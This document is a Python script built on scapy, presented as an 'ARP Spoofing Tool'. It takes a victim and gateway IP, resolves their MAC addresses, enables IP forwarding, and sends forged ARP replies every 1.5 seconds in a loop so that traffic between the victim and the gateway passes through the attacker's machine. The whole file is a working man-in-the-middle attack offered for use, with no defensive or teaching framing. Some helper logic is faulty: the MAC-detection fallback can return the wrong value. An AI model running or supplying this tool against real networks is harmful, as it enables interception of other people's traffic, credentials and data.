#!/usr/bin/env python3
from scapy.all import ARP, Ether, IP, sendp, srp
import time
import sys
import argparse
import threading
import os

def get_mac(ip, retries=5):
    """Get MAC address of a device with retries"""
    for attempt in range(retries):
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), 
            timeout=2, 
            verbose=False
        )
        if ans and len(ans) > 0:
            return ans[0][1].hwsrc
    print(f"[-] Failed to resolve MAC for {ip}")
    return None

def get_our_mac():
    """Get our own machine's MAC address"""
    # Method 1: Use scapy to sniff a packet and extract source MAC
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff"), timeout=2, verbose=False)
    if ans and len(ans) > 0:
        return ans[0][1].src
    
    # Method 2: Fallback to reading /sys/class/net/eth0/address
    try:
        with open('/sys/class/net/eth0/address', 'r') as f:
            return f.read().strip()
    except:
        pass
    
    # Last resort: use first available interface
    import subprocess
    result = subprocess.run(['ip', '-br', 'link'], capture_output=True, text=True)
    for line in result.stdout.split('\n'):
        if ':' in line and len(line.split()) >= 2:
            return line.split()[1]
    
    raise RuntimeError("Could not determine our MAC address")

def arp_spoof(victim_ip, gateway_ip):
    """Send ARP spoofing packets continuously"""
    victim_mac = get_mac(victim_ip)
    gateway_mac = get_mac(gateway_ip)
    attacker_mac = get_our_mac()  # Get OUR machine's MAC
    
    if not victim_mac or not gateway_mac:
        print("[-] Could not resolve MAC addresses. Check IPs and network.")
        return
    
    print(f"[+] ARP Spoofing started")
    print(f"    Attacker IP/MAC: {attacker_mac}")
    print(f"    Victim IP: {victim_ip} | MAC: {victim_mac}")
    print(f"    Gateway IP: {gateway_ip} | MAC: {gateway_mac}")
    
    try:
        while True:
            # Tell victim that gateway is us (our machine)
            sendp(
                ARP(op=2, pdst=victim_ip, hwdst=victim_mac, 
                    psrc=gateway_ip, hwsrc=attacker_mac),  # Claim to be gateway
                verbose=False
            )
            
            # Tell gateway that victim is us (our machine)  
            sendp(
                ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, 
                    psrc=victim_ip, hwsrc=attacker_mac),  # Claim to be victim
                verbose=False
            )
            
            time.sleep(1.5)
            
    except KeyboardInterrupt:
        print("\n[!] Stopping ARP spoofing...")

def main():
    parser = argparse.ArgumentParser(description="ARP Spoofing Tool")
    parser.add_argument("-v", "--victim", required=True, help="Victim IP address")
    parser.add_argument("-g", "--gateway", required=True, help="Gateway IP address")
    
    args = parser.parse_args()
    
    # Enable IP forwarding (requires root)
    try:
        os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
        print("[+] IP Forwarding enabled")
    except PermissionError:
        print("[-] Need sudo/root privileges to enable IP forwarding")
    
    # Start spoofing thread
    spoof_thread = threading.Thread(
        target=arp_spoof, 
        args=(args.victim, args.gateway), 
        daemon=True
    )
    spoof_thread.start()
    
    print("ARP Spoofer running. Press Ctrl+C to stop.")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nShutting down...")

if __name__ == "__main__":
    main()
